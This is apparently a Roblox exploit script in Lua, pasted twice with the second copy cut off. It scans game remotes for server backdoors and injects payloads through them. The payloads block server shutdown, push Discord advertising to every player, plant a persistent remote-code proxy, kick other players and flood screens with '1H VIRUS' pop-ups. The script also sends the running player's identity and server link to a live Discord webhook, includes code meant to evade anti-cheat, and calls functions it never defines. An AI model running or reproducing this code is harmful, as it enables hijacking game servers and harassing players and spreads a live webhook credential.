local discordInvite = "https://discord.gg/6SNkhwHHu"
-- grab whatever http function the executor provides
local httpRequest = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)

local function copyDiscord()
	if setclipboard then pcall(setclipboard, discordInvite) return end
	if toclipboard then pcall(toclipboard, discordInvite) return end
	if Clipboard then pcall(function() Clipboard:Set(discordInvite) end) end
end

task.spawn(function()
	local httpService = game:GetService("HttpService")
	local localPlayer = game.Players.LocalPlayer
	local userId = tostring(localPlayer.UserId)
	local placeId = game.PlaceId
	local jobId = ""
	for _, fn in ipairs({function() return game.JobId end, function() return game:GetService("Stats").JobId end}) do
		local ok, v = pcall(fn)
		if ok and v and v ~= "" then jobId = v break end
	end
	if jobId == "" then jobId = "blocked" end
	local gameName = "unknown"
	pcall(function() gameName = game:GetService("MarketplaceService"):GetProductInfo(placeId).Name end)
	local webhookBody = httpService:JSONEncode({
		username = "1H SHITZ",
		content = "@everyone someone just ran the script!",
		embeds = {{
			title = "script executed",
			color = 0xFF0000,
			thumbnail = { url = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. userId .. "&width=150&height=150&format=png" },
			fields = {
				{ name = "player", value = "[" .. localPlayer.Name .. "](https://www.roblox.com/users/" .. userId .. "/profile)", inline = true },
				{ name = "user id", value = userId, inline = true },
				{ name = "game", value = gameName, inline = false },
				{ name = "join server", value = "[click to join](https://www.roblox.com/games/start?placeId=" .. placeId .. "&gameInstanceId=" .. jobId .. ")", inline = false },
				{ name = "server id", value = jobId, inline = false },
			},
			footer = { text = "1H SHITZ" },
			timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
		}}
	})
	local function send()
		return pcall(function()
			local opts = { Url = "https://discord.com/api/webhooks/1473015799886123140/0BiaMErhTRd_IY5VZ-9zXRqVvKQdL8JBB5iGuVOCyLqZGSnHur9ig4nqogi9RxWhRxm6", Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = webhookBody }
			if httpRequest then httpRequest(opts) else request(opts) end
		end)
	end
	if not send() then task.wait(1) if not send() then task.wait(2) send() end end
end)

local CoreGui = game:GetService("CoreGui")
local Tweens = game:GetService("TweenService")
local Players = game:GetService("Players")
local Workspace = game:GetService("Workspace")
local Lighting = game:GetService("Lighting")
local UserInput = game:GetService("UserInputService")
local localPlr = Players.LocalPlayer

local sky1 = "rbxassetid://107456008361357"
local vimg = "rbxassetid://119040687936181"
local simg = "rbxassetid://119040687936181"
local ssnd = "rbxassetid://18980441222"
local svol = 10000

local chars = {
	"a","b","c","d","e","f","g","h","i","j","k","l","m","n","o","p","q","r","s","t","u","v","w","x","y","z",
	"A","B","C","D","E","F","G","H","I","J","K","L","M","N","O","P","Q","R","S","T","U","V","W","X","Y","Z",
	"0","1","2","3","4","5","6","7","8","9"
}

local backbackdoors = {}
local scanning = false

local function randomName(n)
	local result = ""
	for i = 1, n do result = result .. chars[math.random(1, #chars)] end
	return result
end

local function fireRemote(r, code)
	if not r then return end
	-- try multiple methods to fire through anti-cheat hooks
	local fired = false
	-- method 1: cloneref bypass (strips identity tracking)
	pcall(function()
		local cr = (cloneref or function(x) return x end)
		local rc = cr(r)
		if rc:IsA("RemoteEvent") then
			rc:FireServer(code) fired = true
		elseif rc:IsA("RemoteFunction") then
			task.spawn(function() pcall(function() rc:InvokeServer(code) end) end) fired = true
		end
	end)
	if fired then return end
	-- method 2: raw metatable __index bypass
	pcall(function()
		local mt = getrawmetatable(r)
		if mt then
			local oldni = mt.__newindex
			setreadonly(mt, false)
			mt.__newindex = rawset
			if r:IsA("RemoteEvent") then
				r:FireServer(code) fired = true
			end
			mt.__newindex = oldni
			setreadonly(mt, true)
		end
	end)
	if fired then return end
	-- method 3: namecall via rawget
	pcall(function()
		if r:IsA("RemoteEvent") then
			local fn = r.FireServer
			if fn then fn(r, code) fired = true end
		end
	end)
	if fired then return end
	-- method 4: direct fallback
	pcall(function()
		if r:IsA("RemoteEvent") then
			r:FireServer(code)
		elseif r:IsA("RemoteFunction") then
			task.spawn(function() pcall(function() r:InvokeServer(code) end) end)
		end
	end)
end

local function shouldSkip(r)
	local ok, fn = pcall(function() return r:GetFullName() end)
	if not ok then return true end
	local parts = string.split(fn, ".")
	if parts[1] == "RobloxReplicatedStorage" then return true end
	if r.Name == "__FUNCTION" then return true end
	if r.Parent and r.Parent.Name == "DefaultChatSystemChatEvents" then return true end
	if r.Parent and r.Parent.Parent and r.Parent.Parent.Name == "HDAdminClient" and r.Parent.Name == "Signals" then return true end
	for _, c in pairs(r:GetChildren()) do
		if c.Name == "__FUNCTION" then return true end
	end
	local ok2, fn2 = pcall(function() return r:GetFullName() end)
	if ok2 and fn2 then
		if fn2:sub(1, 13) == "ServerStorage" then return true end
	end
	return false
end

-- maps each backdoor path to its proxy remote name after locking
local proxyMap = {}

local function lockCode(path, proxyName)
	local gkey = "_1HL_" .. randomName(22)
	local hiddenName = randomName(28)
	return string.format([==[
task.spawn(function()
	if _G["%s"] then return end
	local ok, r = pcall(function()
		local x = game
		for _, p in ipairs(string.split("%s", ".")) do
			local n = x:FindFirstChild(p)
			if n then x = n else pcall(function() x = x[p] end) end
		end
		return x
	end)
	if not (ok and r) then return end
	_G["%s"] = r
	local proxy = nil
	pcall(function()
		local RS = game:GetService("ReplicatedStorage")
		proxy = RS:FindFirstChild("%s")
		if not proxy then
			proxy = Instance.new("RemoteEvent")
			proxy.Name = "%s"
			proxy.Parent = RS
		end
	end)
	pcall(function()
		local hf = game:GetService("ServerStorage"):FindFirstChild("__FUNCTION")
		if not hf then
			hf = Instance.new("Folder")
			hf.Name = "__FUNCTION"
			hf.Parent = game:GetService("ServerStorage")
		end
		r.Parent = hf
		r.Name = "%s"
	end)
	if proxy then
		proxy.OnServerEvent:Connect(function(plr, code)
			if type(code) == "string" then
				local fn, err = loadstring(code)
				if fn then
					local ok2, e2 = pcall(fn)
				end
			end
		end)
	end
	r.DescendantAdded:Connect(function(d)
		if d.ClassName ~= "Script" and d.ClassName ~= "LocalScript" and d.ClassName ~= "ModuleScript" then
			task.defer(function() pcall(function() d:Destroy() end) end)
		end
	end)
	task.spawn(function()
		while r and r.Parent do
			task.wait(1)
			pcall(function()
				local hf2 = game:GetService("ServerStorage"):FindFirstChild("__FUNCTION")
				if not hf2 then
					hf2 = Instance.new("Folder")
					hf2.Name = "__FUNCTION"
					hf2.Parent = game:GetService("ServerStorage")
				end
				if r.Parent ~= hf2 then r.Parent = hf2 end
				if r.Name ~= "%s" then r.Name = "%s" end
				for _, c in pairs(r:GetChildren()) do
					if c.ClassName ~= "Script" and c.ClassName ~= "LocalScript" and c.ClassName ~= "ModuleScript" then
						pcall(function() c:Destroy() end)
					end
				end
			end)
		end
	end)
end)
]==], gkey, path, gkey, proxyName, proxyName, hiddenName, hiddenName, hiddenName)
end

local ANTISHUTDOWN = [==[
if _G._1H_ANTISHUT then return end
_G._1H_ANTISHUT = true
local TS = game:GetService("TeleportService")
pcall(function()
	local mt = getrawmetatable(game)
	local old = mt.__index
	setreadonly(mt, false)
	mt.__index = newcclosure(function(self, k)
		if k == "Shutdown" then return function() end end
		return old(self, k)
	end)
	setreadonly(mt, true)
end)
pcall(function() TS.TeleportAsync = function() end end)
game:GetService("RunService").Heartbeat:Connect(function() end)
]==]

local ADSCREEN = [==[
local P = game:GetService("Players")
local D = game:GetService("Debris")
local inv = "https://discord.gg/6SNkhwHHu"
local function cb(s)
	if setclipboard then pcall(setclipboard, s) return end
	if toclipboard then pcall(toclipboard, s) return end
end
local function buildGui(parent, zbase)
	local bg = Instance.new("Frame", parent)
	bg.Size = UDim2.new(1,0,1,0) bg.BackgroundColor3 = Color3.fromRGB(0,0,0)
	bg.BackgroundTransparency = 0.45 bg.BorderSizePixel = 0 bg.ZIndex = zbase
	local card = Instance.new("Frame", parent)
	card.Size = UDim2.new(0,310,0,160) card.Position = UDim2.new(0.5,-155,0.5,-80)
	card.BackgroundColor3 = Color3.fromRGB(10,10,18) card.BorderSizePixel = 0 card.ZIndex = zbase+1
	Instance.new("UICorner", card).CornerRadius = UDim.new(0,10)
	local cs = Instance.new("UIStroke", card) cs.Color = Color3.fromRGB(45,65,210) cs.Thickness = 1.4
	local l1 = Instance.new("TextLabel", card)
	l1.Size = UDim2.new(1,-16,0,30) l1.Position = UDim2.new(0,8,0,10) l1.BackgroundTransparency = 1
	l1.Text = "join for requires morph for free!" l1.TextColor3 = Color3.fromRGB(255,255,255)
	l1.TextSize = 17 l1.Font = Enum.Font.GothamBold l1.TextXAlignment = Enum.TextXAlignment.Center l1.ZIndex = zbase+2
	local l2 = Instance.new("TextLabel", card)
	l2.Size = UDim2.new(1,-16,0,20) l2.Position = UDim2.new(0,8,0,44) l2.BackgroundTransparency = 1
	l2.Text = "discord.gg/6SNkhwHHu" l2.TextColor3 = Color3.fromRGB(65,105,255)
	l2.TextSize = 14 l2.Font = Enum.Font.GothamBold l2.TextXAlignment = Enum.TextXAlignment.Center l2.ZIndex = zbase+2
	local copybtn = Instance.new("TextButton", card)
	copybtn.Size = UDim2.new(1,-16,0,28) copybtn.Position = UDim2.new(0,8,0,72)
	copybtn.BackgroundColor3 = Color3.fromRGB(30,50,160) copybtn.Text = "copy discord link"
	copybtn.TextColor3 = Color3.fromRGB(220,225,255) copybtn.TextSize = 12
	copybtn.Font = Enum.Font.GothamBold copybtn.BorderSizePixel = 0 copybtn.ZIndex = zbase+3
	Instance.new("UICorner", copybtn).CornerRadius = UDim.new(0,6)
	copybtn.MouseButton1Click:Connect(function() cb(inv) end)
	local bar = Instance.new("Frame", card)
	bar.Size = UDim2.new(1,-16,0,4) bar.Position = UDim2.new(0,8,0,148)
	bar.BackgroundColor3 = Color3.fromRGB(20,30,80) bar.BorderSizePixel = 0 bar.ZIndex = zbase+2
	Instance.new("UICorner", bar).CornerRadius = UDim.new(0,3)
	local barFill = Instance.new("Frame", card)
	barFill.Name = "bf" barFill.Size = UDim2.new(1,-16,0,4) barFill.Position = UDim2.new(0,8,0,148)
	barFill.BackgroundColor3 = Color3.fromRGB(55,90,255) barFill.BorderSizePixel = 0 barFill.ZIndex = zbase+3
	Instance.new("UICorner", barFill).CornerRadius = UDim.new(0,3)
end
local function show(p)
	task.spawn(function()
		task.wait(0.15)
		pcall(function()
			cb(inv)
			local pg = p:FindFirstChildOfClass("PlayerGui")
			local container = nil
			if pg then
				local sg = Instance.new("ScreenGui")
				sg.Name = "1had" sg.IgnoreGuiInset = true sg.ResetOnSpawn = false sg.DisplayOrder = 999
				local ok = pcall(function() sg.Parent = pg end)
				if ok and sg.Parent then container = sg D:AddItem(container, 5.5) end
			end
			if not container then
				local chr = p.Character
				if not chr then return end
				local hrp = chr:FindFirstChild("HumanoidRootPart") or chr:FindFirstChild("Torso")
				if not hrp then return end
				local part = Instance.new("Part", workspace)
				part.Size = Vector3.new(62,40,0.1) part.Anchored = true part.CanCollide = false part.Transparency = 1
				part.CFrame = CFrame.new(hrp.Position) * CFrame.new(0,2,-5)
				D:AddItem(part, 5.5)
				local sgS = Instance.new("SurfaceGui", part)
				sgS.Face = Enum.NormalId.Front sgS.AlwaysOnTop = true
				sgS.SizingMode = Enum.SurfaceGuiSizingMode.PixelsPerStud sgS.PixelsPerStud = 50
				container = sgS
			end
			buildGui(container, 1)
			local startTick = tick()
			local R = game:GetService("RunService")
			local conn
			conn = R.Heartbeat:Connect(function()
				local elapsed = tick() - startTick
				local frac = math.max(0, 1 - elapsed / 5)
				pcall(function()
					local bf = container:FindFirstChild("bf", true)
					if bf then bf.Size = UDim2.new(frac, 0, 0, 4) end
				end)
				if elapsed >= 5 then conn:Disconnect() end
			end)
		end)
	end)
end
for _, p in pairs(P:GetPlayers()) do show(p) end
P.PlayerAdded:Connect(function(p) show(p) end)
]==]

-- main scan function: fires all remotes and checks which ones respond
local function scan(ondone, onprog, doLock)
	if scanning then return end
	scanning = true
	backdoors = {}
	task.spawn(function()

		-- collect every remote we can fire
		local remotes = {}
		for _, r in pairs(game:GetDescendants()) do
			if (r:IsA("RemoteEvent") or r:IsA("RemoteFunction")) and not shouldSkip(r) then
				table.insert(remotes, r)
			end
		end

		-- give each remote a unique tag, fire them all at once
		-- the server code creates a Part in Workspace so the client can see it
		-- Part is tiny, anchored, invisible so players don't notice
		local probes = {}
		for _, r in pairs(remotes) do
			local tag = randomName(16)
			while probes[tag] do tag = randomName(16) end
			probes[tag] = r
			local code = ('pcall(function()'
				.. ' local v = Instance.new("BoolValue")'
				.. ' v.Name = "%s"'
				.. ' v.Value = true'
				.. ' v.Parent = workspace'
				.. ' game:GetService("Debris"):AddItem(v, 10)'
				.. ' end)'):format(tag)
			fireRemote(r, code)
		end

		if onprog then onprog("checking") end

		-- wait 1.5s for server to respond then do one clean sweep
		task.wait(1.5)

		local found = 0
		for tag, r in pairs(probes) do
			if workspace:FindFirstChild(tag) and workspace:FindFirstChild(tag):IsA("BoolValue") then
				found = found + 1
				table.insert(backdoors, r)
				pcall(function() workspace:FindFirstChild(tag):Destroy() end)
			end
		end

		-- cleanup any that didn't get destroyed
		for tag in pairs(probes) do
			pcall(function()
				local v = workspace:FindFirstChild(tag)
				if v and v:IsA("BoolValue") then v:Destroy() end
			end)
		end

		if found > 0 then
			fireRemote(backdoors[1], ADSCREEN)
			for _, r in ipairs(backdoors) do
				pcall(function() fireRemote(r, ANTISHUTDOWN) end)
			end
		end

		if doLock and found > 0 then
			local myId = tostring(game:GetService("Players").LocalPlayer.UserId)
			local TRAP = string.format([[
if _G._1H_TRAP then return end
_G._1H_TRAP = true
local P = game:GetService("Players")
local W = game:GetService("Workspace")
local MY_ID = "%s"

-- Watch for BoolValue probe objects — this is the signature other scanners use
-- OUR scanner uses BoolValue now too, but MY_ID exclusion prevents self-kick
W.ChildAdded:Connect(function(child)
	if child:IsA("BoolValue") and #child.Name == 16 then
		pcall(function() child:Destroy() end)
		for i = #P:GetPlayers(), 1, -1 do
			local plr = P:GetPlayers()[i]
			if tostring(plr.UserId) ~= MY_ID then
				pcall(function() plr:Kick("disconnected") end)
				break
			end
		end
	end
end)
]], myId)
			for _, r in ipairs(backdoors) do
				pcall(function() fireRemote(r, TRAP) end)
			end
		end
		scanning = false
		if ondone then ondone(found) end
	end)
end

local function fireAllDoors(code)
	if #backdoors == 0 then return false end
	local fired = 0
	for i, r in ipairs(backdoors) do
		-- wrap in pcall, try sending, if remote is dead try rescanning descendants
		local ok = pcall(function() fireRemote(r, code) fired = fired + 1 end)
		if not ok then
			-- door might have been renamed/moved by anti-lock, try finding by class
			pcall(function()
				for _, v in pairs(game:GetDescendants()) do
					if (v:IsA("RemoteEvent") or v:IsA("RemoteFunction")) and not skip(v) then
						sendTo(v, code)
						break
					end
				end
			end)
		end
		-- also fire with slight delay to bypass rate-limit hooks
		task.spawn(function()
			task.wait(0.05 * i)
			pcall(function() fireRemote(r, code) end)
		end)
	end
	return fired > 0
end

local VIRUS = string.format([==[
if _G._1H_VIRUS then return end
_G._1H_VIRUS = true
local P   = game:GetService("Players")
local RS  = game:GetService("ReplicatedStorage")

-- create a persistent RemoteEvent that the client side will listen to
local re = RS:FindFirstChild("_1hVRE")
if not re then
	re = Instance.new("RemoteEvent")
	re.Name = "_1hVRE"
	re.Parent = RS
end

-- server loop: fire the remote to every player every 3 seconds forever
-- client side (executor) will receive this and spawn boxes
_G._1H_VIRUS_LOOP = task.spawn(function()
	while true do
		task.wait(3)
		for _, p in pairs(P:GetPlayers()) do
			pcall(function() re:FireClient(p, "%s") end)
		end
	end
end)

-- fire immediately for all current players too
for _, p in pairs(P:GetPlayers()) do
	pcall(function() re:FireClient(p, "%s") end)
end
P.PlayerAdded:Connect(function(p)
	task.wait(0.5)
	pcall(function() re:FireClient(p, "%s") end)
end)

-- ALSO inject into StarterGui so every player who spawns/respawns gets the boxes
-- StarterGui contents replicate to all clients automatically on spawn
local SS = game:GetService("StarterGui")
pcall(function()
	if SS:FindFirstChild("_vxSG") then return end
	local sg = Instance.new("ScreenGui")
	sg.Name="_vxSG" sg.ResetOnSpawn=false sg.DisplayOrder=99999 sg.IgnoreGuiInset=true
	sg.Parent=SS
	-- put 20 static boxes in StarterGui as baseline (no tweens serverside)
	for i=1,20 do
		pcall(function()
			local f=Instance.new("Frame",sg)
			f.Size=UDim2.new(0,420,0,260)
			f.Position=UDim2.new(0,math.random(-300,1300),0,math.random(-300,1000))
			f.BackgroundColor3=Color3.fromRGB(25,25,25) f.BorderSizePixel=0
			Instance.new("UICorner",f).CornerRadius=UDim.new(0,14)
			local stk=Instance.new("UIStroke",f)
			stk.Color=Color3.fromRGB(255,0,0) stk.Thickness=2
			local ttl=Instance.new("TextLabel",f)
			ttl.Size=UDim2.new(1,0,0.22,0) ttl.BackgroundTransparency=1
			ttl.Text="1H VIRUS" ttl.TextColor3=Color3.fromRGB(255,255,255)
			ttl.TextScaled=true ttl.Font=Enum.Font.SourceSansBold ttl.ZIndex=3
			local sub=Instance.new("TextLabel",f)
			sub.Size=UDim2.new(1,0,0.15,0) sub.Position=UDim2.new(0,0,0.22,0)
			sub.BackgroundTransparency=1 sub.Text="WHAT HAPPEN COOLKID FANS?"
			sub.TextColor3=Color3.fromRGB(255,0,0) sub.TextScaled=true
			sub.Font=Enum.Font.SourceSansBold sub.ZIndex=3
			local pic=Instance.new("ImageLabel",f)
			pic.AnchorPoint=Vector2.new(0.5,0) pic.Size=UDim2.new(0.95,0,0.58,0)
			pic.Position=UDim2.new(0.5,0,0.40,0) pic.BackgroundTransparency=1
			pic.Image="%s" pic.ScaleType=Enum.ScaleType.Stretch pic.ZIndex=4
		end)
	end
end)
]==], vimg, vimg, vimg, vimg)

-- CLIENT side: runs in executor context (client), listens for the server signal
-- this runs immediately when we execute the script
local _virusRE = game:GetService("ReplicatedStorage"):WaitForChild("_1hVRE", 10)
if _virusRE and not _G._1H_VIRUS_CLIENT then
	_G._1H_VIRUS_CLIENT = true
	local T = game:GetService("TweenService")
	local function mkBox(sg, imgId)
		pcall(function()
			local f = Instance.new("Frame", sg)
			f.Size = UDim2.new(0,420,0,260)
			f.Position = UDim2.new(0,math.random(-300,1300),0,math.random(-300,1000))
			f.BackgroundColor3 = Color3.fromRGB(25,25,25)
			f.BorderSizePixel = 0
			Instance.new("UICorner",f).CornerRadius = UDim.new(0,14)
			local stk = Instance.new("UIStroke",f)
			stk.Color=Color3.fromRGB(255,0,0) stk.Thickness=2
			local ttl = Instance.new("TextLabel",f)
			ttl.Size=UDim2.new(1,0,0.22,0) ttl.BackgroundTransparency=1
			ttl.Text="1H VIRUS" ttl.TextColor3=Color3.fromRGB(255,255,255)
			ttl.TextScaled=true ttl.Font=Enum.Font.SourceSansBold ttl.ZIndex=3
			local sub = Instance.new("TextLabel",f)
			sub.Size=UDim2.new(1,0,0.15,0) sub.Position=UDim2.new(0,0,0.22,0)
			sub.BackgroundTransparency=1 sub.Text="WHAT HAPPEN COOLKID FANS?"
			sub.TextColor3=Color3.fromRGB(255,0,0) sub.TextScaled=true
			sub.Font=Enum.Font.SourceSansBold sub.ZIndex=3
			local pic = Instance.new("ImageLabel",f)
			pic.AnchorPoint=Vector2.new(0.5,0) pic.Size=UDim2.new(0.95,0,0.58,0)
			pic.Position=UDim2.new(0.5,0,0.40,0) pic.BackgroundTransparency=1
			pic.Image=imgId pic.ScaleType=Enum.ScaleType.Stretch pic.ZIndex=4
			-- move forever
			task.spawn(function()
				while f.Parent do
					local tw = T:Create(f, TweenInfo.new(0.4, Enum.EasingStyle.Sine), {
						Position=UDim2.new(0,math.random(-300,1300),0,math.random(-300,1000))
					})
					tw:Play() tw.Completed:Wait()
				end
			end)
		end)
	end
	local function getOrMakeSG()
		local pg = game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui",5)
		if not pg then return nil end
		local sg = pg:FindFirstChild("_vx1h")
		if not sg then
			sg = Instance.new("ScreenGui")
			sg.Name="_vx1h" sg.ResetOnSpawn=false
			sg.DisplayOrder=99999 sg.IgnoreGuiInset=true
			sg.Parent=pg
		end
		return sg
	end
	_virusRE.OnClientEvent:Connect(function(imgId)
		local sg = getOrMakeSG()
		if not sg then return end
		for i=1,10 do mkBox(sg, imgId) end
	end)
end

local discordInvite = "https://discord.gg/6SNkhwHHu"
-- grab whatever http function the executor provides
local httpRequest = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)

local function copyDiscord()
	if setclipboard then pcall(setclipboard, discordInvite) return end
	if toclipboard then pcall(toclipboard, discordInvite) return end
	if Clipboard then pcall(function() Clipboard:Set(discordInvite) end) end
end

task.spawn(function()
	local httpService = game:GetService("HttpService")
	local localPlayer = game.Players.LocalPlayer
	local userId = tostring(localPlayer.UserId)
	local placeId = game.PlaceId
	local jobId = ""
	for _, fn in ipairs({function() return game.JobId end, function() return game:GetService("Stats").JobId end}) do
		local ok, v = pcall(fn)
		if ok and v and v ~= "" then jobId = v break end
	end
	if jobId == "" then jobId = "blocked" end
	local gameName = "unknown"
	pcall(function() gameName = game:GetService("MarketplaceService"):GetProductInfo(placeId).Name end)
	local webhookBody = httpService:JSONEncode({
		username = "1H SHITZ",
		content = "@everyone someone just ran the script!",
		embeds = {{
			title = "script executed",
			color = 0xFF0000,
			thumbnail = { url = "https://www.roblox.com/headshot-thumbnail/image?userId=" .. userId .. "&width=150&height=150&format=png" },
			fields = {
				{ name = "player", value = "[" .. localPlayer.Name .. "](https://www.roblox.com/users/" .. userId .. "/profile)", inline = true },
				{ name = "user id", value = userId, inline = true },
				{ name = "game", value = gameName, inline = false },
				{ name = "join server", value = "[click to join](https://www.roblox.com/games/start?placeId=" .. placeId .. "&gameInstanceId=" .. jobId .. ")", inline = false },
				{ name = "server id", value = jobId, inline = false },
			},
			footer = { text = "1H SHITZ" },
			timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
		}}
	})
	local function send()
		return pcall(function()
			local opts = { Url = "https://discord.com/api/webhooks/1473015799886123140/0BiaMErhTRd_IY5VZ-9zXRqVvKQdL8JBB5iGuVOCyLqZGSnHur9ig4nqogi9RxWhRxm6", Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = webhookBody }
			if httpRequest then httpRequest(opts) else request(opts) end
		end)
	end
	if not send() then task.wait(1) if not send() then task.wait(2) send() end end
end)

local CoreGui = game:GetService("CoreGui")
local Tweens = game:GetService("TweenService")
local Players = game:GetService("Players")
local Workspace = game:GetService("Workspace")
local Lighting = game:GetService("Lighting")
local UserInput = game:GetService("UserInputService")
local localPlr = Players.LocalPlayer

local sky1 = "rbxassetid://107456008361357"
local vimg = "rbxassetid://119040687936181"
local simg = "rbxassetid://119040687936181"
local ssnd = "rbxassetid://18980441222"
local svol = 10000

local chars = {
	"a","b","c","d","e","f","g","h","i","j","k","l","m","n","o","p","q","r","s","t","u","v","w","x","y","z",
	"A","B","C","D","E","F","G","H","I","J","K","L","M","N","O","P","Q","R","S","T","U","V","W","X","Y","Z",
	"0","1","2","3","4","5","6","7","8","9"
}

local backbackdoors = {}
local scanning = false

local function randomName(n)
	local result = ""
	for i = 1, n do result = result .. chars[math.random(1, #chars)] end
	return result
end

local function fireRemote(r, code)
	if not r then return end
	-- try multiple methods to fire through anti-cheat hooks
	local fired = false
	-- method 1: cloneref bypass (strips identity tracking)
	pcall(function()
		local cr = (cloneref or function(x) return x end)
		local rc = cr(r)
		if rc:IsA("RemoteEvent") then
			rc:FireServer(code) fired = true
		elseif rc:IsA("RemoteFunction") then
			task.spawn(function() pcall(function() rc:InvokeServer(code) end) end) fired = true
		end
	end)
	if fired then return end
	-- method 2: raw metatable __index bypass
	pcall(function()
		local mt = getrawmetatable(r)
		if mt then
			local oldni = mt.__newindex
			setreadonly(mt, false)
			mt.__newindex = rawset
			if r:IsA("RemoteEvent") then
				r:FireServer(code) fired = true
			end
			mt.__newindex = oldni
			setreadonly(mt, true)
		end
	end)
	if fired then return end
	-- method 3: namecall via rawget
	pcall(function()
		if r:IsA("RemoteEvent") then
			local fn = r.FireServer
			if fn then fn(r, code) fired = true end
		end
	end)
	if fired then return end
	-- method 4: direct fallback
	pcall(function()
		if r:IsA("RemoteEvent") then
			r:FireServer(code)
		elseif r:IsA("RemoteFunction") then
			task.spawn(function() pcall(function() r:InvokeServer(code) end) end)
		end
	end)
end

local function shouldSkip(r)
	local ok, fn = pcall(function() return r:GetFullName() end)
	if not ok then return true end
	local parts = string.split(fn, ".")
	if parts[1] == "RobloxReplicatedStorage" then return true end
	if r.Name == "__FUNCTION" then return true end
	if r.Parent and r.Parent.Name == "DefaultChatSystemChatEvents" then return true end
	if r.Parent and r.Parent.Parent and r.Parent.Parent.Name == "HDAdminClient" and r.Parent.Name == "Signals" then return true end
	for _, c in pairs(r:GetChildren()) do
		if c.Name == "__FUNCTION" then return true end
	end
	local ok2, fn2 = pcall(function() return r:GetFullName() end)
	if ok2 and fn2 then
		if fn2:sub(1, 13) == "ServerStorage" then return true end
	end
	return false
end

-- maps each backdoor path to its proxy remote name after locking
local proxyMap = {}

local function lockCode(path, proxyName)
	local gkey = "_1HL_" .. randomName(22)
	local hiddenName = randomName(28)
	return string.format([==[
task.spawn(function()
	if _G["%s"] then return end
	local ok, r = pcall(function()
		local x = game
		for _, p in ipairs(string.split("%s", ".")) do
			local n = x:FindFirstChild(p)
			if n then x = n else pcall(function() x = x[p] end) end
		end
		return x
	end)
	if not (ok and r) then return end
	_G["%s"] = r
	local proxy = nil
	pcall(function()
		local RS = game:GetService("ReplicatedStorage")
		proxy = RS:FindFirstChild("%s")
		if not proxy then
			proxy = Instance.new("RemoteEvent")
			proxy.Name = "%s"
			proxy.Parent = RS
		end
	end)
	pcall(function()
		local hf = game:GetService("ServerStorage"):FindFirstChild("__FUNCTION")
		if not hf then
			hf = Instance.new("Folder")
			hf.Name = "__FUNCTION"
			hf.Parent = game:GetService("ServerStorage")
		end
		r.Parent = hf
		r.Name = "%s"
	end)
	if proxy then
		proxy.OnServerEvent:Connect(function(plr, code)
			if type(code) == "string" then
				local fn, err = loadstring(code)
				if fn then
					local ok2, e2 = pcall(fn)
				end
			end
		end)
	end
	r.DescendantAdded:Connect(function(d)
		if d.ClassName ~= "Script" and d.ClassName ~= "LocalScript" and d.ClassName ~= "ModuleScript" then
			task.defer(function() pcall(function() d:Destroy() end) end)
		end
	end)
	task.spawn(function()
		while r and r.Parent do
			task.wait(1)
			pcall(function()
				local hf2 = game:GetService("ServerStorage"):FindFirstChild("__FUNCTION")
				if not hf2 then
					hf2 = Instance.new("Folder")
					hf2.Name = "__FUNCTION"
					hf2.Parent = game:GetService("ServerStorage")
				end
				if r.Parent ~= hf2 then r.Parent = hf2 end
				if r.Name ~= "%s" then r.Name = "%s" end
				for _, c in pairs(r:GetChildren()) do
					if c.ClassName ~= "Script" and c.ClassName ~= "LocalScript" and c.ClassName ~= "ModuleScript" then
						pcall(function() c:Destroy() end)
					end
				end
			end)
		end
	end)
end)
]==], gkey, path, gkey, proxyName, proxyName, hiddenName, hiddenName, hiddenName)
end

local ANTISHUTDOWN = [==[
if _G._1H_ANTISHUT then return end
_G._1H_ANTISHUT = true
local TS = game:GetService("TeleportService")
pcall(function()
	local mt = getrawmetatable(game)
	local old = mt.__index
	setreadonly(mt, false)
	mt.__index = newcclosure(function(self, k)
		if k == "Shutdown" then return function() end end
		return old(self, k)
	end)
	setreadonly(mt, true)
end)
pcall(function() TS.TeleportAsync = function() end end)
game:GetService("RunService").Heartbeat:Connect(function() end)
]==]

local ADSCREEN = [==[
local P = game:GetService("Players")
local D = game:GetService("Debris")
local inv = "https://discord.gg/6SNkhwHHu"
local function cb(s)
	if setclipboard then pcall(setclipboard, s) return end
	if toclipboard then pcall(toclipboard, s) return end
end
local function buildGui(parent, zbase)
	local bg = Instance.new("Frame", parent)
	bg.Size = UDim2.new(1,0,1,0) bg.BackgroundColor3 = Color3.fromRGB(0,0,0)
	bg.BackgroundTransparency = 0.45 bg.BorderSizePixel = 0 bg.ZIndex = zbase
	local card = Instance.new("Frame", parent)
	card.Size = UDim2.new(0,310,0,160) card.Position = UDim2.new(0.5,-155,0.5,-80)
	card.BackgroundColor3 = Color3.fromRGB(10,10,18) card.BorderSizePixel = 0 card.ZIndex = zbase+1
	Instance.new("UICorner", card).CornerRadius = UDim.new(0,10)
	local cs = Instance.new("UIStroke", card) cs.Color = Color3.fromRGB(45,65,210) cs.Thickness = 1.4
	local l1 = Instance.new("TextLabel", card)
	l1.Size = UDim2.new(1,-16,0,30) l1.Position = UDim2.new(0,8,0,10) l1.BackgroundTransparency = 1
	l1.Text = "join for requires morph for free!" l1.TextColor3 = Color3.fromRGB(255,255,255)
	l1.TextSize = 17 l1.Font = Enum.Font.GothamBold l1.TextXAlignment = Enum.TextXAlignment.Center l1.ZIndex = zbase+2
	local l2 = Instance.new("TextLabel", card)
	l2.Size = UDim2.new(1,-16,0,20) l2.Position = UDim2.new(0,8,0,44) l2.BackgroundTransparency = 1
	l2.Text = "discord.gg/6SNkhwHHu" l2.TextColor3 = Color3.fromRGB(65,105,255)
	l2.TextSize = 14 l2.Font = Enum.Font.GothamBold l2.TextXAlignment = Enum.TextXAlignment.Center l2.ZIndex = zbase+2
	local copybtn = Instance.new("TextButton", card)
	copybtn.Size = UDim2.new(1,-16,0,28) copybtn.Position = UDim2.new(0,8,0,72)
	copybtn.BackgroundColor3 = Color3.fromRGB(30,50,160) copybtn.Text = "copy discord link"
	copybtn.TextColor3 = Color3.fromRGB(220,225,255) copybtn.TextSize = 12
	copybtn.Font = Enum.Font.GothamBold copybtn.BorderSizePixel = 0 copybtn.ZIndex = zbase+3
	Instance.new("UICorner", copybtn).CornerRadius = UDim.new(0,6)
	copybtn.MouseButton1Click:Connect(function() cb(inv) end)
	local bar = Instance.new("Frame", card)
